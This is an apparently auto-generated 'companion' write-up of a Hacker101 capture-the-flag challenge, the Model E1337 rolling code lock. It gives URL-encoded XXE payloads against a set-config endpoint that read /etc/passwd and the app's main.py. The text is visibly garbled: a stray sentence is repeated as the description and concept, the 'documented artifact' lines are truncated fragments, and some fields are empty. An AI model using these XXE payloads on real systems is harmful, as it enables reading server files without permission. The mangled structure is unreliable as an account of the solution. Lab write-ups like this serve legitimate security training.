# Model E1337 - Rolling Code Lock - FLAG0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-817E0F5ABC94FD8A`
> Repository: testert1ng/hacker101-ctf
> Original path: model_e1337-rolling_code_lock/flag0/README.md
> Source: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/model_e1337-rolling_code_lock/flag0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hacker 101 CTF
**Difficulty:** 

## Description

Tried couple of different code but all show errors.

## Concept

Tried couple of different code but all show errors.

## Objective

Reproduce the documented solution for Model E1337 - Rolling Code Lock - FLAG0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0x00 Home
- 0x04 XXE
- 0x05 main.py

## Tools

burpsuite

## Phases

### analysis: 0x00 Home

Tried couple of different code but all show errors.

**Expected:** Code incorrect. Expected 06947342

### analysis: 0x04 XXE

Prepare the XXE payload. And encode to [url format][1] http://127.0.0.1/xxxxxxxxxx/set-config?param=%3C%3Fxml%20version%3D%221.0%22%3F%3E%3C%21DOCTYPE%20root%20%5B%3C%21ENTITY%20xxe%20SYSTEM%20%22%2Fetc%2Fpasswd%22%3E%5D%3E%3Cconfig%3E%3Clocation%3E%26xxe%3B%3C%2Flocation%3E%3C%2Fconfig%3E Successfully write in XXE and 302 redirect to admin page and read out /etc/passwd

Documented artifact:
]>&xxe;

**Expected:** %3C%3Fxml%20version%3D%221.0%22%3F%3E%3C%21DOCTYPE%20root%20%5B%3C%21ENTITY%20xxe%20SYSTEM%20%22%2Fetc%2Fpasswd%22%3E%5D%3E%3Cconfig%3E%3Clocation%3E%26xxe%3B%3C%2Flocation%3E%3C%2Fconfig%3E

### analysis: 0x05 main.py

http://127.0.0.1/xxxxxxxxxx/set-config?data=%3C%3Fxml%20version%3D%221.0%22%3F%3E%3C%21DOCTYPE%20root%20%5B%3C%21ENTITY%20xxe%20SYSTEM%20%22main.py%22%3E%5D%3E%3Cconfig%3E%3Clocation%3E%26xxe%3B%3C%2Flocation%3E%3C%2Fconfig%3E Execute and get the FLAG in the [main.py][2] [1]: https://www.urlencoder.org/ [2]: ./main.py

Documented artifact:
]>&xxe;

## Source

- Repository: `testert1ng/hacker101-ctf`
- Path: `model_e1337-rolling_code_lock/flag0/README.md`
- Commit: `dabdea75ac6d72ae5796e5809f4a9330ff9ec301`
- URL: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/model_e1337-rolling_code_lock/flag0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
